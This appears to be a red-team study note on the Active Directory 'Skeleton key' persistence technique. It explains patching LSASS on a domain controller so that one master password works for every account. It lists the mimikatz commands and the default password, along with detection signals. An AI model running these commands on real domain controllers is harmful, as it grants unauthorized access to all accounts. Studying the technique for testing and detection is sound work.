---
note_id: AD-6-05
title: "Skeleton key"
type: technique
phase: persist
mitre: [T1556.001]
impact_tier: tier-0
state_modifying: false
tools: [mimikatz]
canvas_node_id: f5ab04ad1fd5
tags: [active-directory, technique, phase/persist, mitre/T1556.001, tier-0]
---

# Skeleton key

**MITRE:** `T1556.001`  |  **Phase:** `persist`  |  **Tools:** `mimikatz`
> **Detection:** LSASS memory modification on a DC — rare, very high-signal.

---

### Affected object / attribute
**LSASS authentication process** on a DC.

### Concept (deep)
Patch LSASS on the DC so a **master password** works for **any** account alongside the real password. Memory-resident; **does not survive reboot**. Requires DC code execution.

### Commands
```plaintext
mimikatz # privilege::debug
mimikatz # misc::skeleton
# Any account can now authenticate with the skeleton password (default "mimikatz").
```

### Detection
LSASS patch / `misc::skeleton` signatures; **4624** for any user with the master password; **Sysmon 10** on LSASS; reboot invalidates.

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[M5 - Multi-Host - DC Access]] *(LSASS patch)*
- **Tools Used:** [[mimikatz]]
- **Visual Map:** [[AD.canvas]]
